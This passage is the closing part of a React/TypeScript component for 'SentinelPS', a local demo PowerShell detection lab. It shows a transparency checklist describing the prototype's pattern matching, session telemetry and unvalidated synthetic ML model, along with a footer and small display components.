            <section className="panel"><PanelHeader eyebrow="MODEL TRANSPARENCY" title="What this prototype does" meta="READ BEFORE DEPLOYMENT" /><div className="panel-body checklist">
              <div><span className="check yes">✓</span><p><strong>Explainable pattern matching</strong><small>Local rules look for a small set of suspicious command patterns.</small></p></div>
              <div><span className="check yes">✓</span><p><strong>Session telemetry</strong><small>New analysis results are kept in browser memory during this session.</small></p></div>
              <div><span className="check yes">✓</span><p><strong>Optional ML inference endpoint</strong><small>Train the small synthetic baseline locally; predictions are advisory and not production validated.</small></p></div>
              <div><span className="check no">!</span><p><strong>No production model validation</strong><small>The dataset is synthetic and model confidence is not calibrated.</small></p></div>
              <div><span className="check no">!</span><p><strong>No endpoint response actions</strong><small>No containment is simulated or performed; alerts require human investigation.</small></p></div>
            </div></section>
          </div>
        )}
        <footer className="footer"><span>SentinelPS <b>·</b> PowerShell Detection Lab</span><span>LOCAL DEMO ONLY <i /> NO LIVE RESPONSE ACTIONS</span></footer>
        </main>
      </div>
    </div>
  )
}

function Metric({ label, value, icon, tone, detail }: { label: string; value: string; icon: string; tone: string; detail: string }) {
  return <div className="metric-card"><div className="metric-top"><span>{label}</span><span className={`metric-icon ${tone}`}>{icon}</span></div><div className="metric-value">{value}</div><div className="metric-detail"><i className={tone} />{detail}</div></div>
}
function PanelHeader({ eyebrow, title, meta }: { eyebrow: string; title: string; meta: string }) {
  return <div className="panel-header"><div><span className="panel-eyebrow">{eyebrow}</span><h2>{title}</h2></div><span className="panel-meta">{meta}</span></div>
}
function Detail({ label, value, mono = false }: { label: string; value: string; mono?: boolean }) {
  return <div className="detail-row"><span>{label}</span><strong className={mono ? 'mono' : ''}>{value}</strong></div>
}
function Stage({ number, icon, title, description, tags }: { number: string; icon: string; title: string; description: string; tags: string[] }) {
  return <article className="stage-card"><div className="stage-top"><span className="stage-icon">{icon}</span><span className="stage-number">STAGE {number}</span></div><h3>{title}</h3><p>{description}</p><div className="stage-tags">{tags.map((tag) => <span key={tag}>{tag}</span>)}</div></article>
}
export default App
